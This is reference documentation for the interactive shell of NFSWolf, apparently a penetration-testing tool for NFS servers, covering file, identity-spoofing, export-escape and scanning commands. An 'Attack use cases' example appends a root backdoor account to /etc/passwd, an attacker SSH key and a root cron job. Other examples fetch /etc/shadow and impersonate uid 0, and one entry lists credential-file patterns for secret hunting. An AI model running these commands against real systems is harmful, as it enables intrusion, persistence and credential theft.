# Shell Commands

Complete reference for all commands available in the NFSWolf interactive shell. Commands are shared across NFSv2, NFSv3, and NFSv4 through the unified `NfsShell<O: ShellOps>` architecture. Version-specific exceptions are noted where they apply.

Commands that modify the remote filesystem are gated behind `--allow-write` and marked with :material-pencil: below.

## Navigation

### ls

List directory contents.

```
ls [-a] [--sort=FIELD] [-r|--reverse] [path]
```

Default columns: mode, uid, gid, size, mtime, name. With `-a`: adds inode, nlink, used, rdev, atime, ctime. The `.` and `..` entries are always pinned first regardless of sort order. When `path` points to a file, shows that single entry.

| Flag | Description |
|------|-------------|
| `-a` | Show all columns (inode, nlink, used, rdev, atime, ctime) |
| `--sort=FIELD` | Sort by `name` (default), `inode` (or `fileid`), `size`, `uid`, `gid`, `mode` (or `perms`), `mtime` (or `time`), `ctime` (or `change`), `atime` (or `access`). An unrecognised field sorts by name. |
| `-r`, `--reverse` | Reverse sort order |

When sorting by `ctime` or `atime`, that timestamp replaces `mtime` in the default view.

**Aliases:** `dir`, `ll` (equivalent to `ls -a`)

### cd

Change directory. Absolute paths resolve from the export root. `cd /` resets to root without an RPC. After `escape-root`, the root becomes the escaped filesystem root.

```
cd <path>
```

### pwd

Print the current working directory path.

### tree

Recursive directory tree display. Default depth 3. Hidden dot-directories are always traversed. Directories are listed [several at a time](shell.md#speed-over-a-slow-link); the tree is drawn in listing order all the same.

```
tree [depth]
```

### find

Recursive case-insensitive filename search from the current directory.

Directories are listed [several at a time](shell.md#speed-over-a-slow-link), ahead of the search, and matches are printed in the same depth-first order whatever the timing: two runs over an unchanged tree print the same lines in the same order. A directory that cannot be listed is counted, and the count is reported on stderr when the search ends.

```
find <pattern>
```

### grep

Search remote file contents over NFS. Reads files via NFS READ RPCs and matches lines containing the pattern. Binary files (detected by null bytes in the first 512 bytes) are skipped automatically.

A file is searched as it is read, so memory does not grow with the file and there is no size limit. A binary costs one READ: the rest of it is never fetched. In a directory the start of each of the next files is fetched ahead of the search, [several at a time](shell.md#speed-over-a-slow-link), and matches are still printed in listing order. Files and directories that could not be read are counted, and the count is reported on stderr at the end with the first of them.

```
grep [-r] [-i] [-n] <pattern> <path>
```

| Flag | Description |
|------|-------------|
| `-r` | Recurse into subdirectories |
| `-i` | Case-insensitive matching |
| `-n` | Show line numbers |

When `path` is a regular file, searches that file. When `path` is a directory, searches all regular files in that directory. With `-r`, descends into subdirectories recursively. Path defaults to the current directory if omitted.

??? example "Example"
    ```
    nfswolf> grep -rni password /etc
    /etc/login.defs:63:# PASS_MAX_DAYS   Maximum number of days a password may be used.
    /etc/pam.d/common-password:25:password requisite pam_pwquality.so retry=3
    /etc/ssh/sshd_config:58:PasswordAuthentication yes

    nfswolf> grep root /etc/passwd
    /etc/passwd:root:x:0:0:root:/root:/bin/bash
    ```

## File operations

### cat

Read and print file contents to stdout. Truncated at 1 MiB; use `get` for larger files. The file is read with the same pipelined transfer as `get`. **Alias:** `type`

```
cat <file>
```

### get

Download a remote file or directory tree to a local path. **Alias:** `download`

```
get [-r] [--verify <sha256>] <remote> [local]
```

| Flag | Description |
|------|-------------|
| `-r` | Recurse into directories (mirrors tree locally with progress spinner) |
| `--verify HASH` | Assert SHA-256 of downloaded file matches the given hex hash |

If `local` is omitted, saves in the local cwd with the remote basename. If `local` is a directory or ends with `/`, appends the remote basename (scp semantics). Every download reports bytes and SHA-256. A download stops once it runs 256 MiB past the size GETATTR reported, which guards against a server that never sends end-of-file without limiting large files.

Reads use the transfer size the server advertises (NFSv3 FSINFO, NFSv4 `maxread`; 1 MiB on Linux knfsd, 8 KiB on NFSv2) and keep [several READs in flight](shell.md#speed-over-a-slow-link), each on its own pooled connection. Hashing and writing the local file run on a separate thread, overlapping the reads.

With `-r`, listings and files are fetched across the whole tree at once, not directory by directory. Files are not hashed (no hash is shown for them). A file or directory that cannot be fetched is counted and the transfer goes on; the count is reported on stderr at the end, and nothing is left locally for an entry that could not be read.

??? example "Example"
    ```
    nfswolf> get /etc/shadow ./shadow
    saved 1204 bytes -> ./shadow  sha256:a1b2c3d4...

    nfswolf> get -r /etc ./evidence/etc
    saved 2847392 bytes -> ./evidence/etc/
    ```

### put :material-pencil:

Upload a local file or directory tree. Local permissions are preserved. An existing remote file is replaced: it is truncated before the new contents are written. **Alias:** `upload`

```
put [-r] <local> <remote>
```

Writes use the server's advertised transfer size and keep several WRITEs in flight, like `get`. On NFSv3 and NFSv4 they go out `UNSTABLE` and a single COMMIT at the end makes them durable, instead of the server syncing on every write; if the write verifiers do not match the COMMIT's (the server restarted mid-upload and may have lost cached data), the file is written again durably. A file that fits in one WRITE is written durably straight away, which saves the COMMIT round trip. NFSv2 has no unstable writes, so every write is durable.

The local file is read as it is sent, so memory stays bounded whatever its size. With `-r`, directories are made and files sent across the whole tree at once; an entry that cannot be sent is counted and the upload goes on.

### rm :material-pencil:

Remove a remote file. **Alias:** `del`

```
rm <file>
```

### mkdir :material-pencil:

Create a remote directory (mode 0755).

```
mkdir <dir>
```

### rmdir :material-pencil:

Remove an empty remote directory.

```
rmdir <dir>
```

### mv :material-pencil:

Rename or move a remote file or directory. Cross-directory moves are supported if the server allows them. **Alias:** `rename`

```
mv <src> <dst>
```

### cp :material-pencil:

Copy a remote file (READ + CREATE + WRITE). Source permissions are preserved. **Alias:** `copy`

```
cp <src> <dst>
```

### append :material-pencil:

Append data to an existing remote file. Writes at the file's current EOF offset without overwriting existing contents.

```
append <file> <text|0xHEX>
```

Two data formats are supported:

| Format | Syntax | Example |
|--------|--------|---------|
| Text with escapes | Plain string (quote if it contains spaces) | `append /tmp/hosts "10.0.0.1 target\n"` |
| Hex bytes | `0x` prefix followed by hex pairs | `append /tmp/test 0x48656c6c6f` |

Text data supports echo-style escape sequences: `\n` (newline), `\t` (tab), `\r` (carriage return), `\\` (backslash), `\0` (null byte), `\a` (bell), `\b` (backspace). Surrounding double quotes are stripped if present.

??? example "Attack use cases"
    ```
    nfswolf> append /etc/passwd "backdoor:x:0:0::/root:/bin/bash\n"
    appended 32 bytes at offset 1205 (new size 1237)

    nfswolf> append /root/.ssh/authorized_keys "ssh-ed25519 AAAA... attacker\n"
    appended 82 bytes at offset 581 (new size 663)

    nfswolf> append /etc/crontab "* * * * * root /tmp/shell.sh\n"
    appended 29 bytes at offset 863 (new size 892)
    ```

## Links

### symlink :material-pencil:

Create a symbolic link on the remote filesystem. The target is stored as-is.

```
symlink <target> <linkname>
```

### link :material-pencil:

Create a hard link (NFSv3 LINK per RFC 1813 S3.3.15, NFSv2 LINK per RFC 1094 S2.2.13). Both entries must be on the same filesystem.

```
link <existing> <linkname>
```

### readlink

Read and print a symbolic link's target.

```
readlink <path>
```

## Attributes

### stat

Print detailed file attributes (type, mode, nlink, uid, gid, size, used, rdev, fileid, fsid, timestamps). Without a path, shows the current directory.

```
stat [path]
```

### chmod :material-pencil:

Set file mode via SETATTR.

```
chmod <octal-mode> <path>
```

### chown :material-pencil:

Set file owner and/or group via SETATTR. Omit `:<gid>` to change only the owner; use `:<gid>` alone to change only the group.

```
chown <uid>[:<gid>] <path>
```

## Identity

AUTH_SYS credentials are client-asserted (RFC 5531 sec. 14). The server trusts whatever UID/GID the client sends.

### whoami

Print current AUTH_SYS identity: uid, gid, the supplementary groups sent with it (`--gid` plus `--aux-gids`), and hostname. **Alias:** `id`

### uid

Switch UID mid-session. The credential is swapped in place on every NFS version, and the `--aux-gids` groups are kept.

```
uid <n>
```

### gid

Switch GID mid-session.

```
gid <n>
```

### hostname

Show or spoof the AUTH_SYS machine name (RFC 1057 S9.2). Without argument, prints current value.

```
hostname [name]
```

### impersonate

Switch both UID and GID at once. **Alias:** `su`

```
impersonate <uid>:<gid>
```

??? example "Example"
    ```
    nfswolf> impersonate 0:0
    impersonating uid=0 gid=0
    ```

## Devices

### mknod :material-pencil:

Create a character or block device node via MKNOD (RFC 1813 S3.3.11) with mode 0666. Enables raw disk access when the export lacks `nodev` (F-4.3).

```
mknod <name> c|b <major> <minor>
```

!!! warning "NFSv3 and NFSv4 only"
    NFSv2 does not support MKNOD.

## Security analysis

### suid-scan

Recursively walk from the current directory and report all SUID (0o4000) and SGID (0o2000) binaries. Reports mode, owner UID, and full path. Like `find`, the three scans list directories several at a time, print in depth-first order, and report how many directories they could not list.

```
suid-scan
```

### world-writable

Recursively walk and report all entries with the world-write bit (0o002) set. World-writable directories without the sticky bit are particularly interesting for privilege escalation.

```
world-writable
```

### secrets-scan

Recursively walk and report files matching known credential/secret patterns: `id_rsa`, `id_ed25519`, `.env`, `shadow`, `passwd`, `.htpasswd`, `credentials`, `secret`, `password`, `token`, `apikey`, `private_key`, `.pem`, `.p12`, `.kdbx`, `authorized_keys`, `.git-credentials`, `wp-config.php`, `secrets.yaml`, `.aws`, `.ssh`, and more. Files where execute-implies-read (the knfsd `NFSD_MAY_OWNER_OVERRIDE` behavior) are flagged.

```
secrets-scan
```

### exports

Discover sibling exports via LOOKUPP parent traversal (F-2.12). Walks upward from the current directory until the handle stabilizes, then lists child directories at each level. On NFSv4, reveals the full pseudo-FS tree including exports not granted via MOUNT ACLs. Recurses 4 levels deep.

```
exports
```

### last

Decode `/var/log/wtmp` (login history). Parses the 384-byte glibc `struct utmpx` layout and reconstructs sessions per the util-linux 2.42 `last.c` state machine. Optional `N` caps output.

```
last [N]
```

### lastb

Decode `/var/log/btmp` (failed login attempts). Same format as `last`.

```
lastb [N]
```

### lastlog

Decode `/var/log/lastlog` (last login per UID). Maps UIDs to usernames via `/etc/passwd`. If the classic file is absent but the SQLite-backed `lastlog2.db` exists, suggests downloading it for offline analysis.

```
lastlog
```

## Escape

### escape-root

Run the fast escape pipeline to break out of the export boundary and reach the filesystem root. Constructs root handles for the same 17 filesystem types as the [escape](escape.md#supported-filesystem-types) subcommand (tmpfs resists). On success, replaces the shell root and current directory with the escaped handle (prompt changes to `/ [escaped]`).

```
escape-root
```

### mount-handle

Jump to an arbitrary file handle. File handles are bearer tokens (RFC 1094 S2.3.3), so any handle works regardless of export boundaries. Validates with GETATTR before switching.

```
mount-handle <hex>
```

### handle

Print the current directory's raw file handle in hex.

```
handle
```

### root

Probe the obsolete NFSPROC_ROOT (procedure 3) for a MOUNT bypass. A server that responds gives any client a root handle without MOUNT ACL checks.

```
root
```

!!! warning "NFSv2 only"
    On an NFSv3 or NFSv4 session the command sends nothing and says that NFSPROC_ROOT exists only in NFSv2. When a server does return a handle, the shell switches to it and shows the path as `<handle>`.

### verifier

Probe the server's write verifier via COMMIT. The verifier (`writeverf3` on NFSv3, `verifier4` on NFSv4) is an opaque 8-byte value regenerated on reboot (RFC 1813 S3.3.21, RFC 7530 S16.3), enabling reboot detection without write traffic.

```
verifier
```

!!! info "NFSv3 and NFSv4 only"
    NFSv2 has no COMMIT procedure, so there is no write verifier to read.

## Local filesystem

These commands operate on the local (attacker's) machine, not the remote NFS export.

| Command | Syntax | Description |
|---------|--------|-------------|
| `lcd` | `lcd [dir]` | Change local working directory |
| `lls` | `lls [dir]` | List local directory |
| `lpwd` | `lpwd` | Print local working directory |
| `lmkdir` | `lmkdir <dir>` | Create local directory (including parents) |

## Session

| Command | Syntax | Description |
|---------|--------|-------------|
| `history` | `history` | Print command history for this session |
| `help` | `help` or `?` | Print built-in command reference (version-adapted) |
| `exit` | `exit` or `quit` | Exit the shell |

## Command availability by NFS version

| Command | NFSv2 | NFSv3 | NFSv4 | Notes |
|---------|:-----:|:-----:|:-----:|-------|
| All base commands | Yes | Yes | Yes | Shared via `ShellOps` trait |
| `append` | Yes | Yes | Yes | Writes at existing EOF offset |
| `grep` | Yes | Yes | Yes | Content search via READ RPCs |
| `mknod` | -- | Yes | Yes | NFSv2 has no MKNOD procedure |
| `root` | Yes | -- | -- | NFSPROC_ROOT is NFSv2 only |
| `verifier` | -- | Yes | Yes | NFSv2 has no COMMIT |
| `uid`/`gid`/`su` | In-place | In-place | In-place | Credential swap on the shared pool; `--aux-gids` kept |

## See also

- [Shell](shell.md) -- Shell subcommand options, features, and walkthrough
- [Mount](mount.md) -- FUSE mount for using standard tools against NFS exports
